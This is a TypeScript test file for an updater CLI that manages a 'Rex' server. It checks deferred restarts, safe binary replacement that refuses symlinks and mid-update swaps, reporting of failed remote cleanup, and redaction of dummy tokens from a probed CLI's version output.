/** Run the built CLI orphaned, optionally under a `rex`-named shell so the ancestry shows a Rex process. */
async function c5RunUnder(sb: Sandbox, args: string[], rexAncestor: boolean): Promise<Run> {
  const [out, err, code] = ["c5.out", "c5.err", "c5.code"].map((f) => join(sb.root, f)) as [string, string, string];
  rmSync(code, { force: true });
  const cli = `${quote(process.execPath)} ${quote(DIST_CLI)} update ${args.map(quote).join(" ")} >${quote(out)} 2>${quote(err)}`;
  const shell = join(sb.root, "anc", "rex");
  if (rexAncestor && !existsSync(shell)) {
    mkdirSync(join(shell, ".."), { recursive: true });
    symlinkSync(["/bin/bash", "/usr/bin/bash"].find((p) => existsSync(p)) ?? "/bin/sh", shell);
  }
  const inner = rexAncestor
    ? `${quote(shell)} -c ${quote(`${cli}; echo $? >${quote(code)}`)}`
    : `${cli}; echo $? >${quote(code)}`;
  spawnSync("/bin/sh", ["-c", `( ${inner} ) </dev/null >/dev/null 2>&1 &`], { cwd: sb.root, env: sb.env });
  for (let i = 0; i < 1200 && !existsSync(code); i++) await sleep(100);
  await sleep(50);
  return {
    code: Number(readFileSync(code, "utf8")),
    stdout: readFileSync(out, "utf8"),
    stderr: readFileSync(err, "utf8"),
  };
}

test("5c: a coordinator inside the local Rex Server defers a forced local restart as restart_pending", {
  timeout: 300_000,
}, async (t) => {
  const sb = sandbox(t);
  installFakes(sb);
  installRexServer(sb, SESSION);
  const args = ["--local", "--yes", "--force-rex-restart", "--json", "--only", "rex"];
  const cases: Array<[string, NodeJS.ProcessEnv, boolean]> = [
    ["REX_SESSION", { REX_SESSION: "s-user" }, false],
    ["REX_BLOCK", { REX_BLOCK: "block:01" }, false],
    ["a rex process in the ancestry", {}, true],
  ];
  for (const [name, env, ancestor] of cases) {
    const r = await c5RunUnder({ ...sb, env: { ...sb.env, ...env } }, args, ancestor);
    assert.equal(r.code, 0, `${name}: ${r.stdout}\n${r.stderr}`);
    const rex = resultsOf(parse<ReportJson>(r)).get("rex-server")!;
    assert.equal(rex.status, "restart_pending", `${name}: ${rex.note}`);
    const state = name === "REX_SESSION" ? "installed" : "already on disk";
    assert.equal(rex.note, `${state} (coordinator is running inside this Rex server)`, name);
    assert.equal(rex.afterVersion, "1.0.0", name);
    assert.match(readFileSync(rex.logPath!, "utf8"), /restart: deferred/, name);
  }
  const calls = sb.calls();
  assert.equal(calls.filter((c) => c === "brew upgrade rex").length, 3);
  assert.ok(!calls.some((c) => /kickstart|--user restart|^rex server stop/.test(c)), calls.join("\n"));
  assert.equal(c5State(sb).local.instance, "inst-1", "the server this coordinator runs in is never restarted");
});

async function c5Serve(t: TestContext, files: Record<string, Buffer | string>, hook: { fn: (() => void) | null }) {
  const server = createServer((req, res) => {
    const body = files[req.url ?? ""];
    if (body === undefined) return res.writeHead(404).end();
    if (req.url?.endsWith(".tar.gz")) hook.fn?.();
    res.writeHead(200).end(body);
  });
  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
  t.after(() => server.close());
  return `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
}

test("5c: ARCHIVE_SCRIPT refuses symlinked, read-only, and mid-update replaced binaries; LocalRunner resolves the manifest", {
  timeout: 120_000,
}, async (t) => {
  const sb = sandbox(t);
  const { body, sha } = buildRexArchive(sb);
  const os = process.platform === "darwin" ? "darwin" : "linux";
  const arch = process.arch === "arm64" ? "arm64" : "amd64";
  const hook: { fn: (() => void) | null } = { fn: null };
  const files: Record<string, Buffer | string> = { "/rex.tar.gz": body, "/broken": "{not json" };
  const base = await c5Serve(t, files, hook);
  const art = (o: string, filename: string, sum: string) => ({
    os: o,
    arch,
    filename,
    sha256: sum,
    downloadUrl: `${base}/${filename}`,
  });
  files["/manifest/stable"] = JSON.stringify({
    version: "9.9.9",
    artifacts: [art("freebsd", "rex.tar.gz", "0"), art(os, "rex.zip", "1"), art(os, "rex.tar.gz", sha.toUpperCase())],
  });
  const dir = join(sb.root, "opt", "rex");
  const old = `echo "rex 1.0.0"`;
  const fresh = (name = "rex") => script(join(dir, name), old);
  const leftovers = () => readdirSync(dir).filter((f) => f.startsWith(".rex-update."));
  const refuse = async (what: string, dest: string, message: RegExp) => {
    const r = await archiveRun(sb, [`${base}/rex.tar.gz`, sha, "9.9.9", dest]);
    assert.equal(r.status, 1, `${what}: ${r.stdout}`);
    assert.match(r.stderr, message, what);
    assert.deepEqual(leftovers(), [], what);
  };

  const real = fresh("rex-real");
  const link = join(dir, "rex-link");
  symlinkSync(real, link);
  await refuse("a symlink", link, /is not an installed rex binary; nothing was changed/);
  assert.equal(readFileSync(real, "utf8"), `#!/bin/sh\n${old}\n`);

  const dest = fresh();
  if (spawnSync("id", ["-u"], { encoding: "utf8" }).stdout.trim() !== "0") {
    chmodSync(dest, 0o555);
    await refuse("a read-only binary", dest, /cannot write to /);
    chmodSync(dest, 0o755);
    chmodSync(dir, 0o555);
    await refuse("a read-only folder", dest, /cannot write to /);
    chmodSync(dir, 0o755);
  }

  const midUpdate: Array<[string, () => void, (d: string) => void]> = [
    [
      "replaced",
      () => {
        writeFileSync(join(dir, "swap"), "#!/bin/sh\necho rex 5.0.0\n", { mode: 0o755 });
        renameSync(join(dir, "swap"), dest);
      },
      (d) => assert.equal(readFileSync(d, "utf8"), "#!/bin/sh\necho rex 5.0.0\n", "the replacement is kept"),
    ],
    ["removed", () => unlinkSync(dest), (d) => assert.equal(existsSync(d), false, "a removed rex is never recreated")],
    [
      "made read-only",
      () => chmodSync(dest, 0o555),
      (d) => assert.equal(readFileSync(d, "utf8"), `#!/bin/sh\n${old}\n`),
    ],
  ];
  for (const [what, change, check] of midUpdate) {
    fresh();
    hook.fn = change;
    await refuse(
      `${what} mid-update`,
      dest,
      /was removed, replaced, or changed permissions during the update; nothing was changed/,
    );
    hook.fn = null;
    check(dest);
    if (existsSync(dest)) chmodSync(dest, 0o755);
  }

  const resolved = await resolveRelease(`${base}/manifest/stable`, os, arch);
  assert.deepEqual(
    resolved,
    { version: "9.9.9", sha, url: `${base}/rex.tar.gz` },
    "tar.gz wins, the SHA is lowercased",
  );
  assert.equal(
    await resolveRelease(`${base}/manifest/stable`, os === "darwin" ? "linux" : "darwin", arch),
    `no ${os === "darwin" ? "linux" : "darwin"}-${arch} archive in the release manifest`,
  );
  assert.equal(
    await resolveRelease(`${base}/manifest/nightly`, os, arch),
    "could not download the release manifest (HTTP 404)",
  );
  assert.match(String(await resolveRelease(`${base}/broken`, os, arch)), /^could not read the release manifest: /);

  fresh();
  const local = new LocalRunner({ env: sb.env, manifestUrl: (channel) => `${base}/manifest/${channel}` });
  const action = {
    kind: "rex-archive" as const,
    channel: "stable",
    os,
    arch,
    destPath: dest,
    serviceManager: "none" as const,
  };
  const missing = await local.execAction({ ...action, channel: "nightly" }, { timeoutMs: 60_000 });
  assert.equal(missing.exitCode, 1);
  assert.match(missing.stderr, /^rex update: could not download the release manifest \(HTTP 404\)/);
  assert.equal(readFileSync(dest, "utf8"), `#!/bin/sh\n${old}\n`);
  const installed = await local.execAction(action, { timeoutMs: 60_000 });
  assert.equal(installed.exitCode, 0, installed.stderr);
  assert.match(installed.stdout, /installed rex 9\.9\.9 at .*\nversion=9\.9\.9/);
  assert.equal(spawnSync(dest, ["version"], { encoding: "utf8" }).stdout.trim(), "rex 9.9.9");
  assert.deepEqual(leftovers(), []);
});

test("5c: unresolved remote cleanup is reported, blocks the local Rex Server restart, and exits 1", {
  timeout: 240_000,
}, async (t) => {
  const sb = sandbox(t);
  installFakes(sb);
  installRexServer(sb, []);
  script(
    join(sb.bin, "rex"),
    `if [ "$1" = -S ] && [ "$3" = kill ]; then echo "rex $*" >>"$FAKE_ROOT/calls.log"; echo "kill: no reply from host" >&2; exit 1; fi
exec ${quote(process.execPath)} "$FAKE_ROOT/fake-rex.mjs" "$@"`,
  );
  const st = c5State(sb);
  Object.assign(st, {
    hosts: [{ label: "afk", host_id: "H-A", endpoints: ["https://afk.tail.ts.net"] }],
    routes: { afk: "A", "https://afk.tail.ts.net": "A" },
    remotes: { A: { hostId: "H-A" } },
  });
  writeFileSync(join(sb.root, "fake-rex.json"), JSON.stringify(st));

  const r = await run(sb, ["--yes", "--json", "--only", "rex", "--timeout", "60s"]);
  assert.equal(r.code, 1, `${r.stdout}\n${r.stderr}`);
  const report = parse<ReportJson & { cleanupWarnings?: string[] }>(r);
  assert.equal(report.exitCode, 1);
  const warnings = report.cleanupWarnings ?? [];
  assert.ok(
    warnings.some((w) =>
      /could not confirm cleanup of Rex session rex-pack-update-\w+ \(\S+\) on afk: kill: no reply/.test(w),
    ),
    JSON.stringify(warnings),
  );
  const local = report.hosts.find((h) => h.isLocal)!;
  const rex = local.results.find((x) => x.targetId === "rex-server")!;
  assert.equal(rex.status, "skipped");
  assert.match(rex.note ?? "", /temporary sessions on other hosts may still be open/);
  assert.ok(!sb.calls().includes("brew upgrade rex"), "the local Rex Server is not touched");
  assert.ok(!sb.calls().some((c) => c.startsWith("rex server stop") || c.startsWith("launchctl kickstart")));
  assert.equal(
    readdirSync(join(sb.root, "sessions")).length,
    1,
    "the session that could not be killed is still listed",
  );
  assertNoLeaks(r.stdout + r.stderr, "report");
});

test("5c: PROBE_SCRIPT redacts a CLI's --version output on the host before framing it", {
  timeout: 60_000,
}, async (t) => {
  const sb = sandbox(t);
  script(
    join(sb.bin, "claude"),
    `echo "2.1.0 (Claude Code)"
echo "token=$LEAK_TOKEN from https://bob:hunter2@dl.example/pkg?sig=abc123"
echo "Authorization: Bearer $LEAK_TOKEN" >&2`,
  );
  const spec: TargetSpec = {
    ...{ id: "claude", kind: "cli", cli: "claude", label: "claude", command: "claude" },
    ...{ aliases: [], customWrapper: false },
  };
  const nonce = "c5probe0redact";
  const [file, ...args] = probeArgs(nonce, "l", [spec]);
  const r = spawnSync(file!, args, { env: sb.env, encoding: "utf8", timeout: 60_000 });
  assert.equal(r.status, 0, r.stderr);
  const framedOutput = extractFramedText(r.stdout, nonce);
  assert.ok(framedOutput, r.stdout);
  for (const SECRET of LEAKS) {
    assert.ok(!framedOutput.includes(SECRET), `the frame leaked ${SECRET}`);
    assert.ok(!r.stdout.includes(SECRET) && !r.stderr.includes(SECRET), `the host output leaked ${SECRET}`);
  }
  const versionRaw = (JSON.parse(framedOutput) as { clis: Record<string, { versionRaw: string }> }).clis.claude!
    .versionRaw;
  assert.match(versionRaw, /^2\.1\.0 \(Claude Code\)\ntoken=\*\*\* from https:\/\/(\*\*\*:\*\*\*@)?dl\.example\/pkg$/);

  const plan = await b5Plan(sb, "claude");
  assert.equal(plan.get("claude")!.currentVersion, "2.1.0");
  assert.deepEqual(sb.calls(), [], "the probe never ran an update");
});
